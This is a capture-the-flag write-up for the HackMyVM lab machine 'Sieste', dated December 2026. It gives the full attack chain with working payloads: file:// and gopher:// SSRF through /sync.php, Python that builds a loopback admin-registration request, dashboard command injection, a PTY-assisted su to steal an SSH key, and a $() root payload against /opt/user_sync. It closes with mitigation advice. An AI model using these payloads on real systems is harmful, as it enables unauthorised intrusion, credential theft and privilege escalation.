---
layout: page
title: "Sieste - HackMyVM Writeup"
subtitle: "Complete walkthrough of an unauthenticated file:// SSRF and gopher loopback admin registration, dashboard command injection, PTY-assisted key extraction, and a zero-artifact user_sync root payload"
permalink: /ctf/writeups/hackmyvm/sieste/
platform: hackmyvm
machine_name: "Sieste"
difficulty: Hard
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Sieste" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Sieste</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge hard">HARD</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Hard</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: OpenSSH 22, Apache 2.4.66 on 80; Ubuntu 26.04.1, kernel 7.0.0-31"] --> B["/sync.php unauthenticated SSRF accepts file:// and gopher://"]
    B --> C["file:///var/www/html/db.php leaks sieste_app:Containment2026!"]
    B --> D["gopher POST to 127.0.0.1 /api/users/registration.php creates an admin"]
    D --> E["Log in and inject service_name; command execution as www-data"]
    E --> F["Apache namespace blocks sudo and exposes /home/fake read-only"]
    F --> G["script PTY plus su fake; extract id_rsa_fake through the HTTP response"]
    G --> H["SSH as fake; sudo -n -l permits root /opt/user_sync"]
    H --> I["$() payload writes root flag to stderr, restores password, kills outer shell"]
    I --> J["MySQL mirroring skipped; DB row unchanged and no root artifacts left"]
```

> [!NOTE]
> Sieste is a Hard HackMyVM machine by `eMVee`. It has two submission tiers:
> user and root. The user tier is reached by leaking the database password with
> `file://` SSRF, provisioning an admin through a loopback-only gopher POST,
> exploiting dashboard command injection, and extracting `fake`'s private SSH
> key through a PTY-assisted `su` response. Root comes from command substitution
> in the root-owned `/opt/user_sync` helper. Screenshots and retained evidence
> are stored in the companion writeup repository; this page stays text-based.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The target was reachable at `192.168.56.106` over the VirtualBox host-only
network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.106` (DHCP) |
| MAC address | `08:00:27:83:7D:0D` |
| Hostname | `sieste` |
| Host OS | Ubuntu 26.04.1 LTS (Resolute Raccoon) |
| Kernel | `7.0.0-31-generic` |
| Web server | Apache/2.4.66 (Ubuntu) with PHP |
| Remote access | OpenSSH, publickey authentication only |

The imported OVA originally booted with one vCPU and panicked with
`IO-APIC + timer doesn't work!`. Enabling IOAPIC and using two vCPUs produced a
normal boot and the DHCP address above.

Two TCP services were confirmed:

| Port | Protocol | Service | Evidence |
|------|----------|---------|----------|
| 22 | TCP | OpenSSH | SSH banner; password authentication rejected |
| 80 | TCP | Apache/2.4.66 (Ubuntu) / PHP | HTTP `Server` header and PHP responses |

No Nmap CLI scan output was captured; port discovery and service confirmation
were performed against the VirtualBox lab address.

### 2. Web Surface

The initial page is a government-themed portal. The key endpoint is
`/sync.php`, an unauthenticated field-lab synchronization form that accepts a
`report_url` and fetches it with cURL.

| Path | Purpose |
|------|---------|
| `/sync.php` | Unauthenticated cURL SSRF accepting `report_url` |
| `/login.php` | Admin login form |
| `/dashboard.php` | Authenticated service-status dashboard with command injection |
| `/api/users/registration.php` | Loopback-only registration endpoint that assigns `role='admin'` |
| `/var/www/html/db.php` | Database connection configuration |
| `gov.internal` | Loopback-only Apache vhost using `Require local` |

`gov.internal` is configured as a separate vhost but cannot be reached directly
from the attacker host. The SSRF can reach it because the request originates on
the target; its JSON response is narrative and does not provide an independent
path to code execution.

---

## Phase 2: Foothold - SSRF to Admin and Command Injection

### 1. Direct `file://` Disclosure of `db.php`

The `/sync.php` form passes `report_url` to cURL without restricting URL
schemes. Supplying `file:///var/www/html/db.php` returns the PHP source:

```bash
curl -sS -X POST --data-urlencode 'report_url=file:///var/www/html/db.php' \
  http://192.168.56.106/sync.php
```

Relevant disclosed configuration:

```php
$db   = 'sieste_db';
$user = 'sieste_app';
$pass = 'Containment2026!';
```

`file:///etc/passwd` also confirms the local host and accounts. However,
`/home/fake` is not traversable by `www-data`, so the SSRF cannot directly read
`fake`'s SSH private key. OpenSSH also rejects password authentication, so the
reused password `Containment2026!` is not an immediate SSH login.

### 2. Gopher Loopback Admin Registration

`/api/users/registration.php` rejects requests unless `REMOTE_ADDR` is
`127.0.0.1` or `::1`. For a POST it reads `username` and `password` from form
data or JSON and writes:

```sql
INSERT INTO users (username, password_hash, role)
VALUES (:user, :hash, 'admin')
ON DUPLICATE KEY UPDATE password_hash = :hash_update, role = 'admin'
```

It therefore creates or promotes any supplied username to `admin` without
authentication. Because cURL is executing on the target, a `gopher://` URL can
send a complete HTTP POST to the loopback Apache listener.

The gopher payload builds an HTTP request with a correctly calculated
`Content-Length`:

```python
body = urllib.parse.urlencode({"username": "sieste_admin", "password": "AuditPass2026!"})
request = (
    "POST /api/users/registration.php HTTP/1.1\r\n"
    "Host: 127.0.0.1\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {len(body.encode())}\r\n"
    "Connection: close\r\n"
    "\r\n"
    f"{body}"
)
report_url = "gopher://127.0.0.1:80/_" + urllib.parse.quote(request, safe="")
```

Submitting this `report_url` to `/sync.php` returns:

```json
{"status":"SUCCESS","message":"Profile state updated. Identity vector successfully provisioned into administrative clearance group."}
```

### 3. Authenticated Dashboard Command Injection

Logging in at `/login.php` as `sieste_admin:AuditPass2026!` redirects to
`/dashboard.php`. The `service_name` field is passed to:

```php
shell_exec("systemctl status " . $service . " 2>&1")
```

Prefixing a test command with `x >/dev/null 2>&1;` suppresses the invalid
systemctl output:

```text
x >/dev/null 2>&1; id; hostname; uname -a
```

Response:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sieste
Linux sieste 7.0.0-31-generic #31-Ubuntu SMP PREEMPT_DYNAMIC Sat Aug  1 04:26:38 UTC 2026 x86_64 GNU/Linux
```

At this point command execution is available as `www-data`, inside Apache's
service restrictions.

---

## Phase 3: From `www-data` to `fake`

### 1. The Apache Mount-Namespace Barrier

In the Apache service namespace, `/home/fake` is read-only and `sudo` is
unavailable even after switching to `fake`. The web process therefore cannot
append an SSH key to `/home/fake/.ssh/authorized_keys`, and escalating through
`sudo` from this context fails.

The database password is valid as `fake`'s OS password, and `su fake` works if
it receives a controlling terminal. `script` provides that PTY inside the
dashboard command:

```text
x >/dev/null 2>&1; { sleep 1; printf '%s\n' 'Containment2026!'; } | script -q -c "su fake -c 'id; grep HMV ~/user.txt'" /dev/null 2>&1
```

The reflected output confirms `uid=1000(fake)` and the user flag:

```text
HMV(SSRF_F1l3_3num_4nd_G0ph3r_Pwn4g3}
```

### 2. Extracting the SSH Key Through the Response

The same PTY-assisted `su fake` command can read `~/.ssh/id_rsa_fake`. The
OpenSSH private key block is embedded in the dashboard's `.data-output`
element, extracted from the HTTP response, and saved locally. The recovered
key fingerprint is:

```text
SHA256:7PKMffHDcidpNbWJGNC0Cell+/8V9MtuaSkD8UU8vTE
```

No attacker callback listener is needed. The private key itself is not included
in the public writeup package.

### 3. SSH as `fake`

OpenSSH rejects `fake`'s password but accepts the recovered key:

```bash
ssh -i sieste_id_rsa_fake fake@192.168.56.106
```

In the ordinary SSH session the sudo policy is visible:

```text
User fake may run the following commands on sieste:
    (ALL : ALL) NOPASSWD: /usr/bin/sudo -l
    (root) NOPASSWD: /opt/user_sync
```

The earlier denial was a namespace restriction in Apache's service unit, not a
missing host sudo rule.

---

## Phase 4: Root via `/opt/user_sync`

### 1. Helper Behavior

`/opt/user_sync` is root-owned and requires a username and password:

```text
sudo -n /opt/user_sync <username> <password>
```

It refuses system accounts and rejects passwords containing `'`, `;`, or `|`.
Recovered source shows three relevant actions:

1. `echo '<user>:<password>' | chpasswd` - single-quoted, so `$()` is inert,
   but the target OS password is changed to the literal supplied value.
2. `openssl passwd -6 '<password>'` - also single-quoted.
3. A MySQL command constructed inside double quotes that contains
   `# <password>`.

Because the third command is built inside a double-quoted shell context, a
password containing `$()` executes as root before MySQL runs.

### 2. Zero-Artifact Payload

The validated payload is:

```text
$(cat /root/root.txt >&2 && bash -c "chpasswd <<< fake:Containment2026!" && kill -9 $$)
```

Full invocation:

```bash
sudo -n /opt/user_sync fake '$(cat /root/root.txt >&2 && bash -c "chpasswd <<< fake:Containment2026!" && kill -9 $$)' 2>&1
```

The output includes:

```text
HMV(Never_trust_localhost_SIESTE}
```

Why this variant is stronger than the common SUID-shell or `/tmp` flag-copy
approach:

- `cat /root/root.txt >&2` returns the root flag on stderr. No root-readable
  flag file is copied to a world-readable location.
- The first helper step changes `fake`'s OS password to the literal payload. The
  nested `chpasswd` immediately restores `Containment2026!`, keeping the
  password consistent with the database and avoiding account lockout.
- The helper's MySQL mirroring command would evaluate the payload again and
  alter `fake`'s database row. `kill -9 $$` terminates the helper's outer
  `/bin/sh` before it can launch `mysql`. In that shell, `$$` identifies the
  outer shell even from command substitution.
- No SUID binary, root shell, reverse shell, flag copy, or persistent root
  process remains.
- The solver checks `sieste_db.users.password_hash` for `fake` before and after
  the payload and requires the values to match. It also verifies that the
  restored OS password still works with `sudo.ws -k -S -l`.

### 3. Lab-State Note

Before the final `kill -9 $$` payload was developed, an early test changed
`fake`'s database hash once. The retained lab VM still has that earlier
mutation. A fresh VM solved with the final payload does not incur it. The
provisioned `sieste_admin` account remains in the application database unless
explicitly removed.

---

## Comparison With Published Approaches

| Topic | Common published approach | Improvement in this run |
|-------|---------------------------|-------------------------|
| Local files | `file://` used mainly for enumeration | Verified direct `file:///var/www/html/db.php` disclosure |
| Admin creation | Manual gopher payload with hand-computed length | Form body is URL-encoded and `Content-Length` is computed dynamically |
| `www-data` RCE | Reverse shell or callback | Noise suppression plus non-interactive `script`/`su` through the existing response |
| Access to `fake` | Key copy, web shell, or callback listener | Key extracted directly from the reflected command output; no listener |
| Sudo policy | Assumed available from web RCE | Confirmed Apache namespace blocks sudo; SSH as `fake` sees the real policy |
| Root payload | SUID shell or root flag copied to `/tmp` | Root flag on stderr, password restored, outer shell killed before SQL mirroring |
| Side effects | Admin/DB mutation or leftover root artifacts common | DB row verified unchanged, OS password verified restored, no root filesystem artifact |

---

## Automated Exploitation

`tools/sieste_solver.py` automates the full chain against a target address:

```powershell
python tools\sieste_solver.py --base http://192.168.56.106
```

It uses Python 3 with `requests` and `paramiko`, and supports `--admin-user`,
`--admin-pass`, `--key-out`, and `--no-seed-admin`. The solver:

1. Extracts the database password from `db.php` via `file://` SSRF.
2. Sends the gopher registration POST to create or promote the admin account.
3. Logs in and confirms `uid=33(www-data)` command execution.
4. Allocates a PTY with `script`, drives `su fake`, and extracts the private key.
5. Connects over SSH, verifies the `/opt/user_sync` sudo rule, and reads the
   user flag.
6. Records the database hash before and after the root payload, captures the
   root flag, and requires the hash to remain unchanged.
7. Verifies password restoration and writes `loot/solver-run.json`.

The retained result records `database_row_unchanged: true` and
`password_restored: true`, with both flags extracted.

---

## Flags

| Stage | Flag | Source |
|-------|------|--------|
| User | `HMV(SSRF_F1l3_3num_4nd_G0ph3r_Pwn4g3}` | `/home/fake/user.txt` via PTY-backed dashboard shell and SSH |
| Root | `HMV(Never_trust_localhost_SIESTE}` | `/root/root.txt` written to stderr by the root payload |

Both raw flags use `(` as opener and `}` as closer.

---

## Key Takeaways & Mitigation

1. **SSRF requires scheme and destination controls.** `file://` leaked database
   source, and `gopher://` allowed the server to post to a loopback-only admin
   API. Applications should allowlist the intended scheme and collector address
   and reject loopback, link-local, and metadata destinations.
2. **Loopback origin is not authentication.** The registration endpoint trusted
   `127.0.0.1` and assigned `admin` to any username. Internal provisioning
   endpoints need authentication and authorization independent of source IP.
3. **Do not reuse application secrets as OS passwords.** The database password
   was also `fake`'s login password. Publickey-only SSH reduced exposure, but
   web command execution could still drive `su` through a PTY and steal the
   private key.
4. **Outbound filtering does not prevent response-channel pivoting.** A reverse
   shell is not required when command output is reflected. `script` supplied a
   PTY and the existing HTTP response returned the SSH key.
5. **Service namespaces are not privilege boundaries.** Apache's namespace
   blocked `sudo` and hid write access to the home directory, while an SSH
   session saw a root-capable sudo rule. Grant `fake` only the specific command
   required, and do not treat per-service mount namespaces as authorization.
6. **Design privileged helpers to avoid evaluating untrusted input.** Embedding
   the password in a double-quoted shell command allowed `$()` execution as
   root. Passwords should be handled as data through safe arguments or stdin,
   and rejected characters are not a substitute for correct quoting.
7. **Verify cleanup and invariants.** The helper's password change and database
   mirroring are side effects that should be restored or prevented. The final
   payload left no root filesystem artifact, and the solver fails if the DB row
   changes or the original password no longer works.

---

*Writeup by: vulnquest58 | Date: 18 December 2026*
